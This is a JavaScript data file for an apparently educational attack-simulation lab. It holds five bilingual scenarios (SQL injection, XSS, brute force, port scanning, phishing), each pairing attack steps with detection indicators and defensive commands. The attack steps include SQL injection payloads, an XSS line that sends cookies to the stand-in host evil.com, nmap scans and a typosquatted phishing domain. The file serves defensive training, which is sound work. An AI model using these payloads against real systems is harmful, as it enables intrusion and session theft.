/**
 * lib/labScenarios.js — Cyber Attack Simulation Lab Scenarios
 *
 * 5 pre-built attack scenarios with:
 *  - Step-by-step attack walkthrough
 *  - Detection indicators per step
 *  - Simulated IOCs generated for each scenario
 *  - Defensive commands (Linux + Windows)
 */

export const DIFFICULTIES = {
  beginner:     { label_en: 'Beginner',     label_ar: 'مبتدئ',      cls: 'text-green-400  bg-green-500/10  border-green-500/20',  stars: 1 },
  intermediate: { label_en: 'Intermediate', label_ar: 'متوسط',      cls: 'text-yellow-400 bg-yellow-500/10 border-yellow-500/20', stars: 2 },
  advanced:     { label_en: 'Advanced',     label_ar: 'متقدم',       cls: 'text-orange-400 bg-orange-500/10 border-orange-500/20', stars: 3 },
  expert:       { label_en: 'Expert',       label_ar: 'خبير',        cls: 'text-red-400    bg-red-500/10    border-red-500/20',    stars: 4 },
};

export const CATEGORIES = {
  web:     { label_en: 'Web Security',    label_ar: 'أمن الويب',       icon: '🌐' },
  network: { label_en: 'Network',         label_ar: 'الشبكات',          icon: '🔌' },
  social:  { label_en: 'Social Eng.',     label_ar: 'الهندسة الاجتماعية', icon: '🎣' },
  malware: { label_en: 'Malware',         label_ar: 'البرمجيات الخبيثة',  icon: '🦠' },
  access:  { label_en: 'Access Control',  label_ar: 'التحكم في الوصول',   icon: '🔐' },
};

export const LAB_SCENARIOS = [
  {
    id:         'sql-injection',
    icon:       '💉',
    category:   'web',
    difficulty: 'beginner',
    mitre:      ['T1190', 'T1059'],
    title:      { en: 'SQL Injection Attack', ar: 'هجوم SQL Injection' },
    desc:       {
      en: 'Learn how attackers exploit unsanitized database queries to bypass authentication and extract sensitive data.',
      ar: 'تعلم كيف يستغل المهاجمون استعلامات قاعدة البيانات غير المحمية لتجاوز المصادقة وسرقة البيانات.',
    },
    objective:  {
      en: 'Understand SQL Injection mechanics, detection signatures, and defensive code patterns.',
      ar: 'فهم آلية SQL Injection وتوقيعات الكشف وأنماط الكود الدفاعي.',
    },
    steps: [
      {
        id: 1, phase: 'Reconnaissance',
        title:   { en: 'Identify the Login Form', ar: 'تحديد نموذج تسجيل الدخول' },
        attack:  { en: 'Attacker discovers a login page at /admin/login with username and password fields.', ar: 'يكتشف المهاجم صفحة تسجيل دخول في /admin/login بحقلَي اسم المستخدم وكلمة المرور.' },
        detect:  { en: 'No detection at this stage — reconnaissance is passive.', ar: 'لا كشف في هذه المرحلة — الاستطلاع سلبي.' },
        iocs:    [],
      },
      {
        id: 2, phase: 'Exploitation',
        title:   { en: 'Inject Malicious SQL Payload', ar: 'حقن حمولة SQL خبيثة' },
        attack:  { en: 'Attacker enters payload in username field: \' OR \'1\'=\'1\' -- which turns the query into: SELECT * FROM users WHERE username=\'\' OR \'1\'=\'1\' -- bypassing authentication.', ar: 'يُدخل المهاجم في حقل اسم المستخدم: \' OR \'1\'=\'1\' -- مما يحوّل الاستعلام إلى: SELECT * FROM users WHERE username=\'\' OR \'1\'=\'1\' -- متجاوزاً المصادقة.' },
        detect:  { en: 'WAF alert: SQL metacharacter injection detected. Unusual login patterns. Error log: SQLSTATE syntax error.', ar: 'تنبيه WAF: كشف حقن محارف SQL. أنماط تسجيل دخول غير عادية. سجل الأخطاء: SQLSTATE syntax error.' },
        iocs:    ['SQL metacharacter in POST body', 'error: SQLSTATE[42000]', 'Rapid failed logins'],
        defend:  { linux: "grep -r \"'\\|--\\|UNION\" /var/log/nginx/access.log", windows: "Get-Content C:\\inetpub\\logs\\LogFiles\\*.log | Select-String \"UNION|--|\\'\"", note: 'Use parameterized queries / prepared statements in all DB calls.' },
      },
      {
        id: 3, phase: 'Data Exfiltration',
        title:   { en: 'Extract Database Schema', ar: 'استخراج مخطط قاعدة البيانات' },
        attack:  { en: 'With access gained, attacker uses UNION SELECT to enumerate tables: \' UNION SELECT table_name,2,3 FROM information_schema.tables --', ar: 'بعد الوصول، يستخدم المهاجم UNION SELECT لحصر الجداول: \' UNION SELECT table_name,2,3 FROM information_schema.tables --' },
        detect:  { en: 'Anomalous SQL in request body. Response size mismatch. DB query monitoring alert.', ar: 'SQL غير طبيعي في جسم الطلب. عدم تطابق حجم الاستجابة. تنبيه مراقبة استعلامات DB.' },
        iocs:    ['UNION SELECT in URL/body', 'information_schema enumeration', 'DB response anomaly'],
        defend:  { linux: "sudo tail -f /var/log/mysql/mysql.log | grep UNION", windows: "Get-EventLog -LogName Application -Source MySQL | Where-Object {$_.Message -match 'UNION'}", note: 'Enable query logging and audit all DB access. Implement least-privilege DB accounts.' },
      },
      {
        id: 4, phase: 'Mitigation',
        title:   { en: 'Patch and Defend', ar: 'الإصلاح والدفاع' },
        attack:  { en: 'N/A — this step is defensive.', ar: 'لا ينطبق — هذه الخطوة دفاعية.' },
        detect:  { en: 'After patching: WAF blocks all SQL injection attempts. Error rate returns to baseline.', ar: 'بعد التصحيح: يحجب WAF جميع محاولات حقن SQL. يعود معدل الأخطاء إلى مستوى طبيعي.' },
        iocs:    [],
        defend:  { linux: "# Use parameterized queries in PHP:\n$stmt = $pdo->prepare('SELECT * FROM users WHERE username = ?');\n$stmt->execute([$username]);", windows: "// C# parameterized query:\nSqlCommand cmd = new SqlCommand(\"SELECT * FROM users WHERE username=@u\", conn);\ncmd.Parameters.AddWithValue(\"@u\", username);", note: 'Deploy a WAF, use ORMs, validate all input, and never concatenate user input into SQL.' },
      },
    ],
    simulatedIOCs: [
      { ioc: "' OR '1'='1' --",    type: 'signature', severity: 'critical' },
      { ioc: 'UNION SELECT NULL--', type: 'signature', severity: 'critical' },
      { ioc: '10.0.0.105',         type: 'ip',        severity: 'high'     },
    ],
  },

  {
    id:         'xss-attack',
    icon:       '🎭',
    category:   'web',
    difficulty: 'beginner',
    mitre:      ['T1059.007', 'T1185'],
    title:      { en: 'Cross-Site Scripting (XSS)', ar: 'هجوم XSS — البرمجة العابرة للمواقع' },
    desc:       {
      en: 'Explore how attackers inject malicious scripts into web pages to steal cookies, hijack sessions, and redirect victims.',
      ar: 'استكشف كيف يحقن المهاجمون سكريبتات خبيثة في صفحات الويب لسرقة الكوكيز واختطاف الجلسات.',
    },
    objective:  {
      en: 'Understand stored vs reflected XSS, how to detect script injection, and Content Security Policy implementation.',
      ar: 'فهم الفرق بين Stored وReflected XSS، كيفية الكشف عن حقن السكريبت، وتطبيق CSP.',
    },
    steps: [
      {
        id: 1, phase: 'Discovery',
        title:  { en: 'Find Unsanitized Input', ar: 'البحث عن مدخل غير محمي' },
        attack: { en: 'Attacker submits <script>alert(1)</script> in a comment field to test for XSS. If an alert box appears, the input is not sanitized.', ar: 'يُرسل المهاجم <script>alert(1)</script> في حقل التعليقات لاختبار XSS. إذا ظهرت نافذة تنبيه، فالمدخل غير محمي.' },
        detect: { en: 'Browser CSP violation report. WAF alert for <script> in input. XSS filter triggering.', ar: 'تقرير انتهاك CSP من المتصفح. تنبيه WAF لـ <script> في المدخل. تفعيل فلتر XSS.' },
        iocs:   ['<script> tag in user input', 'CSP violation report', 'WAF XSS alert'],
      },
      {
        id: 2, phase: 'Exploitation',
        title:  { en: 'Cookie Theft via XSS', ar: 'سرقة الكوكيز عبر XSS' },
        attack: { en: "Attacker injects: <script>document.location='https://evil.com/?c='+document.cookie</script> into a stored comment. Every visitor's session cookie is sent to the attacker's server.", ar: "يحقن المهاجم: <script>document.location='https://evil.com/?c='+document.cookie</script> في تعليق مخزن. تُرسل كوكيز الجلسة لكل زائر إلى خادم المهاجم." },
        detect: { en: 'Outbound request to unknown domain in browser. CSP report. Session anomaly (same user from two IPs simultaneously).', ar: 'طلب خارجي لنطاق غير معروف في المتصفح. تقرير CSP. شذوذ الجلسة (نفس المستخدم من IP مختلفة في نفس الوقت).' },
        iocs:   ['document.cookie exfiltration', 'Outbound to evil-domain.com', 'Session replay from new IP'],
        defend: { linux: "# Implement CSP header in Nginx:\nadd_header Content-Security-Policy \"default-src 'self'; script-src 'self'\" always;", windows: "# IIS web.config:\n<httpProtocol>\n  <customHeaders>\n    <add name='Content-Security-Policy' value='default-src self'/>\n  </customHeaders>\n</httpProtocol>", note: 'Always encode user output (htmlspecialchars), use HttpOnly cookies, and implement CSP.' },
      },
    ],
    simulatedIOCs: [
      { ioc: '<script>document.cookie</script>', type: 'signature', severity: 'critical' },
      { ioc: 'evil-xss-collector.com',          type: 'domain',    severity: 'critical' },
      { ioc: '45.33.12.88',                     type: 'ip',        severity: 'high'     },
    ],
  },

  {
    id:         'brute-force',
    icon:       '🔨',
    category:   'access',
    difficulty: 'beginner',
    mitre:      ['T1110', 'T1110.001', 'T1110.003'],
    title:      { en: 'Brute Force & Credential Stuffing', ar: 'هجوم القوة الغاشمة وحشو بيانات الاعتماد' },
    desc:       {
      en: 'Simulate automated password attacks — brute force, dictionary, and credential stuffing — and learn how to detect and stop them.',
      ar: 'محاكاة هجمات كلمة المرور الآلية — القوة الغاشمة، القاموس، وحشو بيانات الاعتماد — وتعلم كيف تكتشفها وتوقفها.',
    },
    objective:  {
      en: 'Learn brute force detection thresholds, rate limiting, account lockout policies, and MFA enforcement.',
      ar: 'تعلم عتبات كشف القوة الغاشمة، تحديد المعدل، سياسات قفل الحساب، وتطبيق MFA.',
    },
    steps: [
      {
        id: 1, phase: 'Password Attack',
        title:  { en: 'Automated Login Attempts', ar: 'محاولات تسجيل دخول آلية' },
        attack: { en: 'Attacker uses Hydra/Medusa to try 10,000 common passwords against /login endpoint at 100 requests/second.', ar: 'يستخدم المهاجم Hydra/Medusa لتجربة 10,000 كلمة مرور شائعة ضد نقطة /login بمعدل 100 طلب/ثانية.' },
        detect: { en: '429 Too Many Requests alerts. High failed auth rate in logs. Single IP generating 100+ requests/sec.', ar: 'تنبيهات 429 Too Many Requests. معدل مرتفع من المصادقة الفاشلة. IP واحد يولد 100+ طلب/ثانية.' },
        iocs:   ['100+ failed logins from single IP', '429 response spike', 'Hydra/Medusa user-agent'],
        defend: { linux: "# Fail2ban config:\nfail2ban-client set sshd banip 192.168.1.105\n# Check banned:\nfail2ban-client status sshd", windows: "# PowerShell — block IP in Windows Firewall:\nNew-NetFirewallRule -DisplayName 'Block Attacker' -Direction Inbound -RemoteAddress 192.168.1.105 -Action Block", note: 'Implement account lockout after 5 failures, rate limiting, CAPTCHA, and MFA.' },
      },
      {
        id: 2, phase: 'Credential Stuffing',
        title:  { en: 'Replay Leaked Credentials', ar: 'إعادة استخدام بيانات اعتماد مسربة' },
        attack: { en: 'Attacker uses a leaked credential database (email:password pairs from a previous breach) and tests them on your login endpoint.', ar: 'يستخدم المهاجم قاعدة بيانات بيانات اعتماد مسربة (أزواج email:كلمة المرور من خرق سابق) ويختبرها على نقطة تسجيل الدخول.' },
        detect: { en: 'Distributed source IPs (using proxies/botnets). Unusual geo-login patterns. High success rate compared to normal brute force.', ar: 'عناوين IP موزعة (باستخدام بروكسيات/شبكات بوت). أنماط تسجيل دخول جغرافية غير عادية. معدل نجاح مرتفع مقارنة بالقوة الغاشمة العادية.' },
        iocs:   ['Login from new country/IP', 'HaveIBeenPwned match', 'Distributed login pattern'],
        defend: { linux: "# Check for breached emails:\ncurl -H 'hibp-api-key: KEY' 'https://haveibeenpwned.com/api/v3/breachedaccount/user@company.com'", windows: "# Enable Azure AD Identity Protection:\nSet-AzureADMSConditionalAccessPolicy -PolicyId <id> -State enabled", note: 'Enable MFA for all accounts. Monitor for logins from new locations. Integrate with HaveIBeenPwned API.' },
      },
    ],
    simulatedIOCs: [
      { ioc: '185.220.101.47',  type: 'ip',       severity: 'high'    },
      { ioc: '45.95.147.231',   type: 'ip',       severity: 'high'    },
      { ioc: 'python-requests', type: 'signature', severity: 'medium'  },
    ],
  },

  {
    id:         'port-scanning',
    icon:       '📡',
    category:   'network',
    difficulty: 'intermediate',
    mitre:      ['T1046', 'T1595', 'T1590'],
    title:      { en: 'Network Reconnaissance & Port Scanning', ar: 'استطلاع الشبكة وفحص المنافذ' },
    desc:       {
      en: 'Understand how attackers map your network attack surface using port scanning, OS fingerprinting, and service enumeration.',
      ar: 'افهم كيف يرسم المهاجمون خريطة سطح الهجوم على شبكتك باستخدام فحص المنافذ وبصمة نظام التشغيل وحصر الخدمات.',
    },
    objective:  {
      en: 'Learn port scan detection, how to use IDS/IPS signatures, and network segmentation defensive techniques.',
      ar: 'تعلم كشف فحص المنافذ، كيفية استخدام توقيعات IDS/IPS، وتقنيات تجزئة الشبكة الدفاعية.',
    },
    steps: [
      {
        id: 1, phase: 'Discovery',
        title:  { en: 'SYN Scan (Half-Open)', ar: 'فحص SYN (نصف مفتوح)' },
        attack: { en: 'Attacker runs: nmap -sS -T4 192.168.1.0/24 — SYN packets sent to all ports, never completing the TCP handshake. Identifies open ports while minimizing logging.', ar: 'يُشغّل المهاجم: nmap -sS -T4 192.168.1.0/24 — تُرسل حزم SYN لجميع المنافذ دون إكمال مصافحة TCP. يحدد المنافذ المفتوحة مع تقليل التسجيل.' },
        detect: { en: 'IDS/IPS: Port scan signature (many SYN packets, no ACK). Firewall log: hundreds of connections from single IP in <1 second.', ar: 'IDS/IPS: توقيع فحص المنافذ (حزم SYN كثيرة بدون ACK). سجل جدار الحماية: مئات الاتصالات من IP واحد في أقل من ثانية.' },
        iocs:   ['SYN flood from single IP', 'TCP half-open connections spike', 'Nmap OS fingerprint probe'],
        defend: { linux: "# Detect with tcpdump:\ntcpdump -i eth0 'tcp[tcpflags] == tcp-syn'\n# Block with iptables:\niptables -A INPUT -p tcp --tcp-flags ALL SYN -m limit --limit 1/s -j ACCEPT\niptables -A INPUT -p tcp --tcp-flags ALL SYN -j DROP", windows: "# Enable Windows Defender Firewall logging:\nnetsh advfirewall set currentprofile logging droppedconnections enable\nGet-WinEvent -LogName 'Microsoft-Windows-Windows Firewall With Advanced Security/Firewall'", note: 'Implement port knocking, network segmentation, and deploy an IDS/IPS solution (Suricata/Snort).' },
      },
      {
        id: 2, phase: 'Enumeration',
        title:  { en: 'Service & Version Detection', ar: 'كشف الخدمات والإصدارات' },
        attack: { en: 'Attacker runs: nmap -sV -A 192.168.1.50 — identifies exact software versions running on open ports, enabling targeted CVE exploitation.', ar: 'يُشغّل المهاجم: nmap -sV -A 192.168.1.50 — يحدد إصدارات البرامج الدقيقة على المنافذ المفتوحة، مما يُتيح استغلال CVE محدد.' },
        detect: { en: 'Probe packets matching known Nmap signatures. Service banner being probed.', ar: 'حزم استطلاع تطابق توقيعات Nmap المعروفة. فحص بانر الخدمة.' },
        iocs:   ['Nmap service probe signatures', 'Banner grabbing patterns', 'Multi-port enumeration'],
        defend: { linux: "# Disable service banners in Nginx:\nserver_tokens off;\n# SSH banner:\necho 'Banner /etc/ssh/banner.txt' >> /etc/ssh/sshd_config\necho 'Authorized access only' > /etc/ssh/banner.txt", windows: "# Disable SMB v1:\nSet-SmbServerConfiguration -EnableSMB1Protocol $false -Force\n# Remove Windows version from HTTP response:\nSet-ItemProperty -Path 'HKLM:\\SYSTEM\\CurrentControlSet\\Services\\HTTP\\Parameters' -Name DisableServerHeader -Value 1", note: 'Remove version banners, disable unused services, and firewall all non-essential ports.' },
      },
    ],
    simulatedIOCs: [
      { ioc: '178.62.55.220',  type: 'ip',       severity: 'high'   },
      { ioc: 'Nmap/7.94',      type: 'signature', severity: 'medium' },
      { ioc: 'masscan/1.3',    type: 'signature', severity: 'high'   },
    ],
  },

  {
    id:         'phishing-campaign',
    icon:       '🎣',
    category:   'social',
    difficulty: 'intermediate',
    mitre:      ['T1566', 'T1566.001', 'T1598'],
    title:      { en: 'Phishing Campaign Simulation', ar: 'محاكاة حملة تصيد احتيالي' },
    desc:       {
      en: 'Walk through a complete spear-phishing campaign: domain registration, email crafting, payload delivery, and credential harvesting.',
      ar: 'اتبع حملة تصيد احتيالي موجه كاملة: تسجيل النطاق، صياغة البريد، إيصال الحمولة، وحصاد بيانات الاعتماد.',
    },
    objective:  {
      en: 'Identify phishing indicators, typosquatted domains, email header anomalies, and implement anti-phishing controls.',
      ar: 'تحديد مؤشرات التصيد، النطاقات المتشابهة، شذوذات رأس البريد الإلكتروني، وتطبيق ضوابط مكافحة التصيد.',
    },
    steps: [
      {
        id: 1, phase: 'Infrastructure Setup',
        title:  { en: 'Register Lookalike Domain', ar: 'تسجيل نطاق مشابه' },
        attack: { en: "Attacker registers typosquatted domain: 'paypa1.com' (digit 1 not letter l) or 'company-security.com' to impersonate a trusted brand.", ar: "يسجّل المهاجم نطاقاً مشابهاً: 'paypa1.com' (رقم 1 وليس حرف l) أو 'company-security.com' لانتحال صفة علامة تجارية موثوقة." },
        detect: { en: 'Brand monitoring alerts. Domain registration feed for lookalike domains. Certificate Transparency log monitoring.', ar: 'تنبيهات مراقبة العلامة التجارية. تغذية تسجيل النطاق للنطاقات المشابهة. مراقبة سجل شفافية الشهادة.' },
        iocs:   ['paypa1.com', 'company-secure-login.net', 'WHOIS age < 7 days'],
        defend: { linux: "# Check certificate transparency:\ncurl 'https://crt.sh/?q=%25company.com&output=json' | python3 -m json.tool | grep name_value", windows: "# Monitor new domain registrations via API:\nInvoke-RestMethod 'https://domains-monitor.com/api/v1/typosquatting/company.com'", note: 'Register common typosquats of your domain. Monitor Certificate Transparency logs. Use DMARC/DKIM/SPF.' },
      },
      {
        id: 2, phase: 'Email Delivery',
        title:  { en: 'Craft & Send Phishing Email', ar: 'صياغة وإرسال بريد التصيد' },
        attack: { en: "Email sent from: security@paypa1.com claiming 'Unusual activity on your account — verify now'. Contains link to credential harvesting page.", ar: "بريد مُرسَل من: security@paypa1.com يدّعي 'نشاط غير معتاد على حسابك — تحقق الآن'. يحتوي على رابط لصفحة حصاد بيانات الاعتماد." },
        detect: { en: 'SPF FAIL (sending domain ≠ email header domain). DMARC reject policy. Email gateway flags lookalike domain.', ar: 'فشل SPF (نطاق الإرسال ≠ نطاق رأس البريد). سياسة رفض DMARC. بوابة البريد تُعلّم نطاقاً مشابهاً.' },
        iocs:   ['SPF:FAIL in email headers', 'paypa1.com in From:', 'Suspicious link in body'],
        defend: { linux: "# Check SPF record:\ndig TXT company.com | grep spf\n# Verify DMARC:\ndig TXT _dmarc.company.com", windows: "# Check email headers in Exchange:\nGet-MessageTraceDetail -MessageTraceId <id> | Format-List\n# Review DMARC reports:\nGet-Content C:\\DMARC\\reports\\*.xml", note: 'Implement SPF, DKIM, and DMARC with p=reject policy. Train employees on phishing recognition.' },
      },
      {
        id: 3, phase: 'Credential Harvest',
        title:  { en: 'Fake Login Page', ar: 'صفحة تسجيل دخول مزيفة' },
        attack: { en: 'Victim clicks link, lands on pixel-perfect copy of company login page. Credentials submitted go to attacker database, then user is redirected to real site.', ar: 'الضحية تنقر الرابط وتصل إلى نسخة مطابقة من صفحة تسجيل دخول الشركة. بيانات الاعتماد المُدخلة تذهب لقاعدة بيانات المهاجم، ثم يُعاد توجيه المستخدم للموقع الحقيقي.' },
        detect: { en: 'Impossible Travel: Login from UAE then 5 min later from Russia. New device fingerprint. Credential usage immediately after phishing click.', ar: 'سفر مستحيل: تسجيل دخول من الإمارات ثم بعد 5 دقائق من روسيا. بصمة جهاز جديدة. استخدام بيانات الاعتماد فوراً بعد النقر على التصيد.' },
        iocs:   ['Impossible Travel alert', 'New device login', 'paypa1.com in browser history'],
        defend: { linux: "# Force MFA via SSH:\necho 'AuthenticationMethods publickey,keyboard-interactive' >> /etc/ssh/sshd_config\n# Monitor failed logins:\nfail2ban-client status sshd", windows: "# Enable MFA in Azure AD:\nSet-MsolUser -UserPrincipalName user@company.com -StrongAuthenticationRequirements @(...)\n# Enable Impossible Travel policy:\nNew-AzureADMSConditionalAccessPolicy -DisplayName 'Impossible Travel Block'", note: 'MFA is the single most effective control against credential phishing. Implement security awareness training.' },
      },
    ],
    simulatedIOCs: [
      { ioc: 'paypa1-security.com',   type: 'domain', severity: 'critical' },
      { ioc: '185.220.101.200',       type: 'ip',     severity: 'high'     },
      { ioc: 'company-secure-vfy.net', type: 'domain', severity: 'critical' },
    ],
  },
];

export const SCENARIO_BY_ID = Object.fromEntries(LAB_SCENARIOS.map(s => [s.id, s]));
